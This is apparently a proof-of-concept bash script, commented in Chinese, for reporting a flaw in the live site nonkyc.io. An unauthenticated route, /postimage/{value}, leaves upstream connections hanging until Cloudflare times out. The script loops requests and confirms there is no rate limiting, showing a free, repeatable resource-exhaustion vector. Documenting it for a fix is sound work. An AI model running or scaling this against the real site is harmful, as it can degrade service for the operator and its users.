#!/usr/bin/env bash
# nonkyc.io 主站未认证路由 GET /postimage/{任意} -> 源站挂起，Cloudflare 31s/62s 后回 504
#
# 漏洞形态：Sails.js Cloud.setup 里注册了路由 /postimage/:unused?，但 handler 不回包；
#           任何未认证 GET 都会让上游连接悬挂，直到 CF 判上游超时返回 504 "error code: 504"。
# 前置：零账号 / 零 Cookie / 零鉴权头；curl -m 必须 >= 75（31s/62s 两档才回）；
#       路径值不含点号（含点号在路由层快速 404，打不到挂起点）；有系统代理时 --noproxy '*'。
# 铁律：必须先跑基线，再跑挂起点，再换值重复 —— 只打一发无法区分超时档位与网络问题。

H=nonkyc.io
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 0) 站点基线（必做）：排除网络/代理故障
curl -sS -m 15 -o /dev/null \
  -w 'baseline  code=%{http_code} time=%{time_total} size=%{size_download}\n' \
  --noproxy '*' -A "$UA" "https://$H/"
# 期望：code=200 time≈3-4 size≈119209

# 1) 挂起点：无任何响应头，约 31s 后由 CF 返回 504
curl -sS -m 75 -A "$UA" --noproxy '*' \
  -D postimage_1.hdr -o postimage_1.body \
  -w 'hang#1    code=%{http_code} time=%{time_total} size=%{size_download}\n' \
  "https://$H/postimage/1"
# 期望：code=504 time≈31.x size=16；body 恰为 "error code: 504\n"

# 2) 同一 URL 重复一次：落 61s 档即证明时长是源站/边缘超时抖动，与 id 无关
curl -sS -m 75 -A "$UA" --noproxy '*' \
  -w 'hang#2    code=%{http_code} time=%{time_total} size=%{size_download}\n' \
  "https://$H/postimage/1"
# 期望：code=504 time≈61.x size=16（与 #1 状态码/长度/头逐字节同构，仅耗时不同）

# 3) 换值串行（间隔 ~1s）：验证零限速、零衰减、与存在性无关
for v in 3 4 5 999999 999999 4c726ad5-7679-4018-94e6-fc9b434d356b-w212-h120; do
  curl -sS -m 75 -A "$UA" --noproxy '*' \
    -w "  $v -> code=%{http_code} time=%{time_total} size=%{size_download}\n" \
    "https://$H/postimage/$v"
  sleep 1
done
# 期望：全部 504 / 16B，耗时落在 31s 与 62s 两簇；无 429 / Retry-After / x-ratelimit

# 4) 阴性对照：路径值带点号 -> 路由层快速 404（证明必须打专用路由，不是任意路径都挂）
curl -sS -m 20 -A "$UA" --noproxy '*' \
  -w 'dot-path  code=%{http_code} time=%{time_total} size=%{size_download}\n' \
  "https://$H/postimage/a.png"

# 判据汇总
#   baseline 200/3-4s  且  /postimage/<无点号值> 504/16B/31±1s 或 62±1s
#   同一 id 两次落不同档      => 时长是超时抖动，非对象级慢查询
#   多值多份全部同构 504       => 可反复触发、每次占用上游 >=31s、无成本
#   /postimage/a.png 快速 404  => 命中点在 /postimage/:unused? 这条路由